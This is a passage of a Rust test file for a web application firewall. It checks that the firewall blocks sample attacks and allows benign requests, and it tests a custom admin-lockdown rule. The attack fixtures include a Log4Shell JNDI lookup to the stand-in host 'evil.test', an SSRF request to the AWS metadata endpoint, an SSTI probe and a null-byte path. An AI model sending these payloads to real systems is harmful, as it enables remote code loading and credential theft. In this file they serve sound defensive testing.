            ("ssrf-aws", b"GET /fetch?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("log4shell-ua", b"GET / HTTP/1.1\r\nHost: aegis.local\r\nUser-Agent: ${jndi:ldap://evil.test/a}\r\n\r\n"),
            ("ssti", b"POST /render HTTP/1.1\r\nHost: aegis.local\r\nContent-Length: 11\r\n\r\n{{7*7}}test"),
            ("null-byte", b"GET /img.png%00.php HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
        ];

        for (name, raw) in attacks {
            let req = mk_req(raw);
            let verdict = waf.inspect(&req, ip);
            assert_eq!(verdict.action, WafAction::Block, "attack '{name}' was NOT blocked: {verdict:?}");
        }
    }

    #[test]
    fn waf_benign_requests_hit_avx2_fast_path_with_zero_false_positives() {
        let waf = WafEngine::new(WafMode::Enforce);
        let ip = IpAddr::V4(Ipv4Addr::LOCALHOST);

        let clean_get = mk_req(
            b"GET /assets/app.bundle.js HTTP/1.1\r\nHost: aegis.local\r\nUser-Agent: Mozilla/5.0\r\nAccept: application/javascript\r\n\r\n",
        );
        let v1 = waf.inspect(&clean_get, ip);
        assert_eq!(v1.action, WafAction::Allow);
        assert!(v1.fast_path_bypassed, "clean static GET must hit AVX2 fast path");

        let clean_json = mk_req(
            b"POST /api/orders HTTP/1.1\r\nHost: aegis.local\r\nContent-Type: application/json\r\nContent-Length: 38\r\n\r\n{\"symbol\":\"NVDA\",\"qty\":100,\"side\":\"B\"}",
        );
        let v2 = waf.inspect(&clean_json, ip);
        assert_eq!(v2.action, WafAction::Allow, "clean JSON POST had false positive: {v2:?}");
    }

    #[test]
    fn custom_dsl_rule_cidr_and_path_matching() {
        let waf = WafEngine::new(WafMode::Enforce);
        let rule = CustomRule::parse(
            "ADMIN-LOCKDOWN",
            "http.path starts_with \"/admin\" and not ip.src in 10.0.0.0/8 -> block",
        )
        .unwrap();
        waf.add_custom_rule(rule);

        let admin_req = mk_req(b"GET /admin/keys HTTP/1.1\r\nHost: aegis.local\r\n\r\n");
        // External IP blocked
        let ext = waf.inspect(&admin_req, IpAddr::V4(Ipv4Addr::new(203, 0, 113, 5)));
        assert_eq!(ext.action, WafAction::Block);
        assert_eq!(ext.matches[0].rule_id, "ADMIN-LOCKDOWN");

        // Internal 10.x IP allowed
        let internal = waf.inspect(&admin_req, IpAddr::V4(Ipv4Addr::new(10, 42, 0, 7)));
        assert_eq!(internal.action, WafAction::Allow);
    }
}
